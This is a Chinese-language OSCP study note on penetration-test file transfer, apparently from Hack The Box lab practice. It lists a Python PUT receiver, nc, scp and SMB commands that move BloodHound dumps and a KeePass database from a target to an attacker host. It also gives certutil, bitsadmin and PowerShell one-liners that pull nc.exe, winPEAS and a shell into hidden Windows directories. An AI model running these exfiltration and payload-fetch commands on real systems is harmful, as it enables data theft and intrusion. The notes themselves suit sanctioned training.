---
title: "文件传输"
published: 2024-10-11T14:52:00.000+00:00
description: "1、kali web服务搭建 2、kali 开启python接收http服务，靶机上传 3、nc文件传输 4、scp 5、impacket工具包，smbserver.py 6、windows文件下载： 7、bitsadmin 8、power"
category: "OSCP笔记"
tags: ["文件传输"]
draft: false
lang: zh_CN
---
1、kali web服务搭建
```
服务搭建： 
python2:python2 -m SimpleHTTPServer 
python3:python3 -m http.server 
php:php -S 0:80
```

2、kali 开启python接收http服务，靶机上传

```

import sys
import signal
from threading import Thread
from BaseHTTPServer import HTTPServer, BaseHTTPRequestHandler



class PUTHandler(BaseHTTPRequestHandler):
    def do_PUT(self):
        length = int(self.headers['Content-Length'])
        content = self.rfile.read(length)
        self.send_response(200)
        with open(self.path[1:], "w") as f:
            f.write(content)


def run_on(port):
    print("Starting a HTTP PUT Server on {0} port {1} (http://{0}:{1}) ...".format(sys.argv[1], port))
    server_address = (sys.argv[1], port)
    httpd = HTTPServer(server_address, PUTHandler)
    httpd.serve_forever()


if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage:\n\tpython {0} ip 1337".format(sys.argv[0]))
        sys.exit(1)
    ports = [int(arg) for arg in sys.argv[2:]]
    try:
        for port_number in ports:
            server = Thread(target=run_on, args=[port_number])
            server.daemon = True # Do not make us wait for you to exit
        server.start()
        signal.pause() # Wait for interrupt signal, e.g. KeyboardInterrupt
    except KeyboardInterrupt:
        print "\nPython HTTP PUT Server Stoped."
        sys.exit(1)


kali开启：sudo python2 put.py ip 80
靶机上传: 
powershell 可能出错
curl --upload-file 20240128065938_BloodHound.zip http://10.10.16.4
wget --method=PUT --post-file=20240128065938_BloodHound.zip http://10.10.16.4/
```

3、nc文件传输

```
powershell 调用可能出错！！：
kali: nc -lvvp 4444 > 20240128075745_BloodHound.zip
靶机：nc.exe 10.10.16.4 4444 < 20240128075745_BloodHound.zip
```

4、scp

```
kali 开启ssh:
sudo systemctl restart ssh.service
传输：
scp C:\Users\miscsvc\Documents\20240128065938_BloodHound.zip kali@10.10.16.4:/home/kali/Desktop/HTB/Scrambled/20240128065938_BloodHound.zip 

如果是windows机器ssh开启，目录可以试试/

密钥方式：
scp -i id_rsa username@ip:路径 路径 -P port

sshpass -p 密码 scp -P 端口 源文件 目标文件

无需确认：
-o StrictHostKeyChecking=no

```
5、impacket工具包，smbserver.py


```
定位：
locate smbserver

python smbserver.py share .

目标机访问：
\\ip\share\文件 


上传：
net use z: \\10.10.16.4\share /user:user pass copy 20240128065938_BloodHound.zip  z:
或者：
copy plum.sqlite-wal \\10.10.16.5\share
下载也可用上面这条

powershell:
$sourceFile = "C:\users\jim\documents\Database.kdbx"
$destinationPath = "\192.168.45.222\anonymous_share\data.kdbx"
Copy-Item -Path $sourceFile -Destination $destinationPath


net use M: \\10.10.16.14\mane /user:smbuser password

dir M:\
```
6、windows文件下载：

```
certutil -urlcache -split -f http://192.168.45.185/nc.exe c:\windows\system32\spool\drivers\color\

C:\Windows\Temp\b.exe

这个目录
c:\windows\system32\spool\drivers\color\
%temp%

curl http://{lhost}:8080/{command_shell} -o c:\Windows\Temp\{command_shell}
```


7、bitsadmin

```
bitsadmin /transfer myDownLoadJob /download /priority normal "http://10.10.90.147:8000/winPEASx64.exe" "C:\Windows\System32\spool\drivers\color\winPEASx64.exe"
bitsadmin /rawreturn /transfer getfile http://url/s.zip c:\s1.zip
bitsadmin /rawreturn /transfer getpayload http://url/c.zip c:\c1.zip
```
8、powershell

```
iwr -uri http://192.168.118.2/winPEASx64.exe -Outfile winPEAS.exe



```
